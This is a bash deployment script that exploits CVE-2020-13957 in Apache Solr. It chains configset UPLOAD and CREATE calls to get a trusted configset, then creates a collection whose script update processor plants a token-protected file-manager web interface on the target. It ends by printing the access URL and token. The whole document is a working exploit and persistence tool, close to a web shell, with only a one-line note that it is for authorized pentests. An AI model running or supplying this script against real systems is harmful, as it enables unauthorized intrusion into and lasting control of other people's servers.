#!/usr/bin/env bash
# Deploy the Solr-native file manager configset to a target Solr host.
# Pattern: CVE-2020-13957 (configset UPLOAD -> untrusted, configs?action=CREATE
# derives a trusted copy dropping trusted=false -> collection -> script update
# processor chain). Intended for authorized pentest targets only.
#
# Usage:
#   ./deploy.sh <solr_base_url> [target_node]
#
# Examples:
#   ./deploy.sh http://34.48.104.74:8983
#   ./deploy.sh http://34.48.104.74:8983 34.48.104.74:8983_solr
#
# Optional environment:
#   FM_TOKEN=<token>   reuse an existing token (required if the target already
#                      has /var/solr/data/fm.token with a different value)
#
# Re-run safety: existing collections/configsets are never modified; every run
# creates fresh fmcfgbase_<ts>, fmcfg_<ts>, files_<ts> and removes only the
# base configset after the derived one is created. Use ./cleanup.sh to remove
# the rest.
set -euo pipefail

if [[ $# -lt 1 ]]; then
  echo "usage: $0 <solr_base_url> [target_node]" >&2
  exit 1
fi

B="${1%/}"
NODE="${2:-}"
HERE="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"
ZIP="$HERE/solr_configset.zip"

if [[ ! -f "$ZIP" ]]; then
  echo "missing $ZIP" >&2
  exit 1
fi

TS=$(date +%s)
BASE="fmcfgbase_$TS"
DER="fmcfg_$TS"
COL="files_$TS"
TOKEN="${FM_TOKEN:-$(openssl rand -hex 24)}"

say() { printf '\n=== %s ===\n' "$*"; }
urldecode() { python3 -c 'import sys,urllib.parse;print(urllib.parse.unquote(sys.stdin.read()))'; }

say "upload base configset $BASE"
curl -sS --max-time 60 -X POST -H 'Content-Type: application/octet-stream' \
  --data-binary @"$ZIP" \
  "$B/solr/admin/configs?action=UPLOAD&name=$BASE&wt=json" | tee /tmp/deploy_upload.$$.json
echo
grep -q '"status":0' /tmp/deploy_upload.$$.json || { echo "UPLOAD failed" >&2; exit 1; }

say "derive trusted configset $DER"
curl -sS --max-time 60 \
  "$B/solr/admin/configs?action=CREATE&name=$DER&baseConfigSet=$BASE&wt=json" | tee /tmp/deploy_der.$$.json
echo
grep -q '"status":0' /tmp/deploy_der.$$.json || { echo "configset CREATE failed" >&2; exit 1; }

say "create collection $COL"
CREATE_URL="$B/solr/admin/collections?action=CREATE&name=$COL&collection.configName=$DER&numShards=1&replicationFactor=1&maxShardsPerNode=1&wt=json"
if [[ -n "$NODE" ]]; then
  CREATE_URL="$CREATE_URL&createNodeSet=$NODE"
fi
curl -sS --max-time 180 "$CREATE_URL" | tee /tmp/deploy_col.$$.json
echo
grep -q '"status":0' /tmp/deploy_col.$$.json || { echo "collection CREATE failed" >&2; exit 1; }

say "delete base configset $BASE (derived stays)"
curl -sS --max-time 60 \
  "$B/solr/admin/configs?action=DELETE&name=$BASE&wt=json"
echo

say "initialize file manager token"
INIT_RESP=$(curl -sS --max-time 60 -X POST -H 'Content-Type: application/json' \
  --data-binary "[{\"id\":\"fmreq\",\"fm_op\":\"init\",\"fm_token\":\"$TOKEN\"}]" \
  "$B/solr/$COL/update?commit=true&wt=json")
echo "$INIT_RESP"

say "verify init result"
SELECT_URL="$B/solr/$COL/select?q=id:fmreq&fl=fm_result&wt=json"
RES=$(curl -sS --max-time 30 "$SELECT_URL")
echo "$RES"
printf '%s' "$RES" > /tmp/deploy_verify.$$.json
python3 - /tmp/deploy_verify.$$.json <<'PY' || exit 1
import json, sys
try:
    with open(sys.argv[1]) as fh:
        j = json.load(fh)
    docs = j["response"]["docs"]
    assert len(docs) == 1, f"expected 1 fmreq doc, got {len(docs)}"
    r = json.loads(docs[0]["fm_result"])
    print("init result:", r)
    if not r.get("ok"):
        raise SystemExit("init failed: " + str(r))
except SystemExit:
    raise
except Exception as e:
    raise SystemExit(f"verification failed: {e}")
PY

rm -f /tmp/deploy_upload.$$.json /tmp/deploy_der.$$.json /tmp/deploy_col.$$.json /tmp/deploy_verify.$$.json

cat <<EOF

=== deployed ===
collection        : $COL
configset         : $DER
target node       : ${NODE:-<auto>}
UI URL            : $B/solr/$COL/fm?file=fm.html&contentType=text%2Fhtml
token             : $TOKEN
token location   : /var/solr/data/fm.token on the Solr host (0600, owner solr)
cleanup           : $HERE/cleanup.sh $B $COL $DER
EOF
